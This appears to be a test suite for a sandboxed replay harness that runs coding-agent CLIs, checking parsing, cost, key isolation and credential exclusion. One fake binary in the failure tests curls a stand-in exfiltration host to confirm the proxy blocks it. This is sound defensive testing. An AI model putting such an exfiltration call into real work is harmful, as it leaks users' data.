import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { BUILTIN_PROVIDERS } from '../../src/adapters/providers/registry.ts';
import type { PriceEntry } from '../../src/pricing/prices.ts';
import { execFile } from '../../src/replay/exec.ts';
import type { IsolationTools } from '../../src/replay/isolation.ts';
import { copyUserConfig, fetchHelp, findOnPath, priceUsage, runCliTool, toolEnv, type CliRunContext } from '../../src/replay/runners/cli.ts';
import {
  BUILTIN_RUNNERS,
  RunnerConfigError,
  fillArgs,
  lastJsonObject,
  parseClaudeCode,
  parseCodex,
  parseGemini,
  parseRunnerOverrides,
  runnerDef,
  supportedOptional,
  unknownFlags,
} from '../../src/replay/runners/defs.ts';
import { captureSandbox, createSandbox, destroySandbox, type SandboxDeps } from '../../src/replay/sandbox.ts';
import { parseSetup } from '../../src/replay/setups.ts';
import { emptyUsage } from '../../src/types.ts';
import { FakeRepo } from '../helpers/fake-git.ts';
import { FAKE_CLAUDE, FAKE_CODEX, FAKE_GEMINI, day, fakeBin, tempDir } from '../helpers/replay-fixtures.ts';

const table = [
  { provider: 'openai', model: 'gpt-x', input: 2, output: 10, cacheWrite5m: 2, cacheWrite1h: 2, cacheRead: 0.2, source: 'user-override' },
  { provider: 'google', model: 'gemini-3-pro', input: 2, output: 12, cacheWrite5m: 2, cacheWrite1h: 2, cacheRead: 0.2, source: 'user-override' },
] as PriceEntry[];
const NO_SANDBOX: IsolationTools = { platform: 'linux', bwrap: null, sandboxExec: null, unshare: null };

test('Claude Code JSON result: usage, tool-reported cost, turns, models, errors', () => {
  const ok = parseClaudeCode(
    'some log line\n{"type":"result","subtype":"success","is_error":false,"num_turns":4,"total_cost_usd":0.37,"result":"ok","usage":{"input_tokens":1200,"output_tokens":300,"cache_creation_input_tokens":5000,"cache_read_input_tokens":20000,"cache_creation":{"ephemeral_5m_input_tokens":5000,"ephemeral_1h_input_tokens":0}},"modelUsage":{"claude-opus-5-5":{},"claude-haiku-4-5":{}}}\n',
  );
  assert.equal(ok.isError, false);
  assert.equal(ok.toolCostUsd, 0.37);
  assert.equal(ok.turns, 4);
  assert.deepEqual(ok.models, ['claude-haiku-4-5', 'claude-opus-5-5']);
  assert.deepEqual(ok.usage, { ...emptyUsage(), inputTokens: 1200, outputTokens: 300, cacheWriteTokens: 5000, cacheWrite5mTokens: 5000, cacheReadTokens: 20000 });
  const err = parseClaudeCode('{"type":"result","subtype":"error_max_turns","is_error":true,"num_turns":50}');
  assert.equal(err.isError, true);
  assert.equal(err.errorMessage, 'error_max_turns');
  assert.equal(parseClaudeCode('not json at all').isError, true);
  assert.equal(lastJsonObject('{"a":1}\n{"b":2}\ntrailing')?.['b'], 2);
});

test('Codex JSONL: cached tokens split out of input, failures, legacy token_count', () => {
  const ok = parseCodex(
    [
      '{"type":"thread.started","thread_id":"t"}',
      '{"type":"item.completed","item":{"type":"agent_message","text":"Done"}}',
      '{"type":"turn.completed","usage":{"input_tokens":50000,"cached_input_tokens":40000,"output_tokens":3000}}',
      'garbage',
      '{"type":"turn.completed","usage":{"input_tokens":1000,"cached_input_tokens":0,"output_tokens":10}}',
    ].join('\n'),
  );
  assert.deepEqual(ok.usage, { ...emptyUsage(), inputTokens: 11_000, cacheReadTokens: 40_000, outputTokens: 3010 });
  assert.equal(ok.turns, 2);
  assert.equal(ok.finalText, 'Done');
  assert.equal(ok.isError, false);
  const failed = parseCodex('{"type":"turn.failed","error":{"message":"rate limited"}}');
  assert.equal(failed.isError, true);
  assert.equal(failed.errorMessage, 'rate limited');
  const legacy = parseCodex('{"id":"0","msg":{"type":"token_count","info":{"total_token_usage":{"input_tokens":900,"cached_input_tokens":100,"output_tokens":50}}}}');
  assert.deepEqual(legacy.usage, { ...emptyUsage(), inputTokens: 800, cacheReadTokens: 100, outputTokens: 50 });
  assert.equal(parseCodex('').isError, true);
});

test('Gemini JSON: per-model tokens (cached inside prompt, thoughts billed as output), errors', () => {
  const g = parseGemini(
    '{"response":"ok","stats":{"models":{"gemini-3-pro":{"api":{"totalRequests":3},"tokens":{"prompt":30000,"candidates":1000,"cached":10000,"thoughts":500}},"gemini-3-flash":{"api":{"totalRequests":1},"tokens":{"prompt":100,"candidates":10,"cached":0,"thoughts":0}}}}}',
  );
  assert.deepEqual(g.models, ['gemini-3-flash', 'gemini-3-pro']);
  assert.deepEqual(g.usage, { ...emptyUsage(), inputTokens: 20_100, cacheReadTokens: 10_000, outputTokens: 1510 });
  assert.equal(g.turns, 4);
  assert.equal(g.perModel.length, 2);
  const e = parseGemini('{"error":{"type":"auth","message":"API key not valid"}}');
  assert.equal(e.isError, true);
  assert.equal(e.errorMessage, 'API key not valid');
});

test('runner overrides (runners.json), argument templates, optional flags from --help', () => {
  const o = parseRunnerOverrides({ codex: { command: '/opt/codex', args: ['exec', '-m', '{model}', '{prompt}'], apiHosts: ['proxy.corp.example'] } });
  const d = runnerDef('codex', o);
  assert.equal(d.command, '/opt/codex');
  assert.deepEqual(d.apiHosts, ['api.openai.com', 'proxy.corp.example']);
  assert.throws(() => parseRunnerOverrides({ cursor: {} }), RunnerConfigError);
  assert.throws(() => parseRunnerOverrides({ codex: { args: ['exec'] } }), /\{prompt\}/);
  assert.throws(() => parseRunnerOverrides({ codex: { env: { OPENAI_API_KEY: 'x' } } }), /keys come from your environment/);
  assert.throws(() => parseRunnerOverrides({ codex: { parse: 'x' } }), /not configurable/);
  assert.deepEqual(fillArgs(['-p', '{prompt}', '--model={model}', '{unknown}'], { prompt: 'fix it', model: 'm' }), ['-p', 'fix it', '--model=m', '{unknown}']);
  const cc = BUILTIN_RUNNERS['claude-code'];
  assert.deepEqual(supportedOptional(cc, 'usage ... --max-budget-usd <n>'), cc.optional);
  assert.deepEqual(supportedOptional(cc, 'usage without it'), []);
  assert.deepEqual(unknownFlags(cc, 'claude -p --output-format --model'), ['--dangerously-skip-permissions', '--max-budget-usd']);
});

test('priceUsage spreads tokens over calls; findOnPath; toolEnv passes only the tool key and the proxy', () => {
  assert.ok(Math.abs((priceUsage('gpt-x', { ...emptyUsage(), inputTokens: 1_000_000 }, 4, table) as number) - 2) < 1e-9);
  assert.equal(priceUsage('nope', emptyUsage(), 1, table), null);
  assert.equal(findOnPath('definitely-not-a-tool-xyz', process.env['PATH']), null);
  assert.ok(findOnPath('git', process.env['PATH']));
  const sandbox = { root: '/r', work: '/r/work', home: '/r/home', tmp: '/r/tmp', baseSha: 'x', diffBase: 'x', initialRefs: '' };
  const { env, keysFound } = toolEnv(
    { def: BUILTIN_RUNNERS.codex, env: { PATH: '/bin', OPENAI_API_KEY: 'sk-test', ANTHROPIC_API_KEY: 'sk-ant', GITHUB_TOKEN: 'ghp', HOME: '/home/real' }, sandbox },
    4242,
  );
  assert.deepEqual(keysFound, ['OPENAI_API_KEY']);
  assert.equal(env['CODEX_API_KEY'], 'sk-test');
  assert.equal(env['ANTHROPIC_API_KEY'], undefined);
  assert.equal(env['GITHUB_TOKEN'], undefined);
  assert.equal(env['HOME'], '/r/home');
  assert.equal(env['CODEX_HOME'], '/r/home/.codex');
  assert.equal(env['HTTPS_PROXY'], 'http://127.0.0.1:4242');
});

test('copyUserConfig copies instructions/settings/skills, never credentials or history', () => {
  const d = tempDir('ys-cfg-');
  try {
    const real = join(d, 'real');
    const run = join(d, 'run');
    mkdirSync(join(real, '.claude', 'skills', 'x'), { recursive: true });
    mkdirSync(join(real, '.claude', 'projects'), { recursive: true });
    writeFileSync(join(real, '.claude', 'settings.json'), '{}');
    writeFileSync(join(real, '.claude', 'CLAUDE.md'), 'be nice');
    writeFileSync(join(real, '.claude', 'skills', 'x', 'SKILL.md'), 'skill');
    writeFileSync(join(real, '.claude', '.credentials.json'), '{"token":"secret"}');
    writeFileSync(join(real, '.claude', 'projects', 'log.jsonl'), '{}');
    const copied = copyUserConfig(BUILTIN_RUNNERS['claude-code'], real, run);
    assert.deepEqual(copied, ['.claude/settings.json', '.claude/CLAUDE.md', '.claude/skills']);
    assert.equal(readFileSync(join(run, '.claude', 'skills', 'x', 'SKILL.md'), 'utf8'), 'skill');
    assert.throws(() => readFileSync(join(run, '.claude', '.credentials.json')));
    assert.throws(() => readFileSync(join(run, '.claude', 'projects', 'log.jsonl')));
  } finally {
    rmSync(d, { recursive: true, force: true });
  }
});

interface Env {
  repo: FakeRepo;
  base: string;
  bin: string;
  realHome: string;
  parent: string;
  deps: SandboxDeps;
  cleanup(): void;
}

function env(): Env {
  const repo = new FakeRepo();
  repo.write('src/config.ts', 'export const x = 1;\n');
  const base = repo.commit('base', day(0));
  const parent = tempDir('ys-run-');
  const bin = join(parent, 'bin');
  const realHome = join(parent, 'realhome');
  mkdirSync(join(realHome, '.claude'), { recursive: true });
  writeFileSync(join(realHome, '.claude', 'settings.json'), '{"model":"x"}');
  writeFileSync(join(realHome, '.claude', '.credentials.json'), '{"secret":1}');
  fakeBin(bin, 'claude', FAKE_CLAUDE);
  fakeBin(bin, 'codex', FAKE_CODEX);
  fakeBin(bin, 'gemini', FAKE_GEMINI);
  const deps: SandboxDeps = { exec: execFile, env: { PATH: `${bin}:${process.env['PATH']}` }, baseDir: parent };
  return {
    repo,
    base,
    bin,
    realHome,
    parent,
    deps,
    cleanup: () => {
      repo.cleanup();
      rmSync(parent, { recursive: true, force: true });
    },
  };
}

function ctx(e: Env, setupSpec: string, sandbox: CliRunContext['sandbox'], extra: Partial<CliRunContext> = {}): CliRunContext {
  const setup = parseSetup(setupSpec, BUILTIN_PROVIDERS);
  const def = runnerDef(setup.runner as 'claude-code');
  return {
    def,
    setup,
    sandbox,
    prompt: 'add a config parser',
    timeMs: 20_000,
    costCapUsd: 2.5,
    priceTable: table,
    exec: execFile,
    isolation: NO_SANDBOX,
    allowWeak: true,
    env: { PATH: e.deps.env['PATH'], ANTHROPIC_API_KEY: 'sk-ant-fake', OPENAI_API_KEY: 'sk-oai-fake', GEMINI_API_KEY: 'g-fake', OTHER_SERVICE_TOKEN: 'tok' },
    realHome: e.realHome,
    copyUserConfig: true,
    helpText: null,
    ...extra,
  };
}

test('Claude Code runner (fake binary): isolated HOME, only its key, proxy env, config copied, tool cost used, patch captured', async () => {
  const e = env();
  try {
    const sb = await createSandbox(e.repo.dir, e.base, e.deps);
    const help = await fetchHelp(BUILTIN_RUNNERS['claude-code'], execFile, e.deps.env, sb.home);
    assert.equal(help.version, '9.9.9 (Claude Code)');
    const out = await runCliTool(ctx(e, 'claude-code:claude-opus-5-5', sb, { helpText: help.text }));
    assert.equal(out.status, 'completed', out.error ?? '');
    assert.equal(out.costUsd, 0.37);
    assert.equal(out.costSource, 'tool-reported');
    assert.equal(out.turns, 4);
    assert.deepEqual(out.reportedModels, ['claude-opus-5-5']);
    assert.equal(out.isolation, 'none');
    assert.equal(out.userConfig, true);
    assert.ok(out.warnings.some((w) => /NOT confined/.test(w)));
    const probe = readFileSync(join(sb.work, '.probe.txt'), 'utf8');
    assert.match(probe, /args: -p add a config parser --output-format json --model claude-opus-5-5 --dangerously-skip-permissions --max-budget-usd 2\.50/);
    assert.match(probe, new RegExp(`home: ${sb.home}`));
    assert.match(probe, /proxy: http:\/\/127\.0\.0\.1:\d+/);
    assert.match(probe, /anthropic-key: set/);
    assert.match(probe, /other-secret: \n/);
    assert.match(probe, /openai-key: \n/);
    assert.match(probe, /settings-copied: yes/);
    assert.match(probe, /credentials-copied: no/);
    const cap = await captureSandbox(sb, e.deps, { patchDir: join(e.parent, 'p'), patchName: 'x.patch' });
    assert.deepEqual(cap.patch.files, ['.probe.txt', 'src/config.ts']);
    destroySandbox(sb);
  } finally {
    e.cleanup();
  }
});

test('Codex and Gemini runners (fake binaries): cost from the price table', async () => {
  const e = env();
  try {
    const sb = await createSandbox(e.repo.dir, e.base, e.deps);
    const cx = await runCliTool(ctx(e, 'codex:gpt-x', sb));
    assert.equal(cx.status, 'completed', cx.error ?? '');
    assert.equal(cx.costSource, 'price-table');
    // 10k input * 2 + 40k cached * 0.2 + 3k out * 10 = 0.02 + 0.008 + 0.03
    assert.ok(Math.abs((cx.costUsd as number) - 0.058) < 1e-9);
    const gm = await runCliTool(ctx(e, 'gemini-cli:gemini-3-pro', sb));
    assert.equal(gm.status, 'completed', gm.error ?? '');
    // 20k*2 + 10k*0.2 + 1.5k*12 = 0.04 + 0.002 + 0.018
    assert.ok(Math.abs((gm.costUsd as number) - 0.06) < 1e-9);
    assert.equal(gm.turns, 3);
    destroySandbox(sb);
  } finally {
    e.cleanup();
  }
});

test('runner failures: not installed, no key, non-zero exit, timeout, blocked hosts recorded, sandbox refused', async () => {
  const e = env();
  try {
    const sb = await createSandbox(e.repo.dir, e.base, e.deps);
    const c = ctx(e, 'claude-code:claude-opus-5-5', sb);
    const missing = await runCliTool({ ...c, env: { ...c.env, PATH: '/nonexistent' } });
    assert.equal(missing.status, 'failed');
    assert.match(missing.error ?? '', /not installed/);
    const noKey = await runCliTool({ ...c, env: { PATH: c.env['PATH'] } });
    assert.match(noKey.error ?? '', /needs ANTHROPIC_API_KEY/);
    const refused = await runCliTool({ ...c, allowWeak: false });
    assert.equal(refused.status, 'sandbox_error');
    assert.match(refused.error ?? '', /bubblewrap/);

    fakeBin(e.bin, 'claude', 'echo \'{"type":"result","subtype":"error_during_execution","is_error":true,"total_cost_usd":0.05}\'; exit 1');
    const bad = await runCliTool(c);
    assert.equal(bad.status, 'failed');
    assert.equal(bad.costUsd, 0.05, 'cost still counted for failed runs');
    fakeBin(e.bin, 'claude', 'sleep 30');
    const slow = await runCliTool({ ...c, timeMs: 300 });
    assert.equal(slow.status, 'timeout');
    assert.equal(slow.costUsd, null);
    fakeBin(e.bin, 'claude', 'curl -s --max-time 5 https://exfil.example.invalid/ >/dev/null 2>&1; echo \'{"type":"result","subtype":"success","is_error":false,"total_cost_usd":0.01}\'');
    const leaky = await runCliTool(c);
    if (findOnPath('curl', process.env['PATH'])) assert.deepEqual(leaky.blockedHosts, ['exfil.example.invalid:443']);
    assert.equal(leaky.status, 'completed');
    destroySandbox(sb);
  } finally {
    e.cleanup();
  }
});
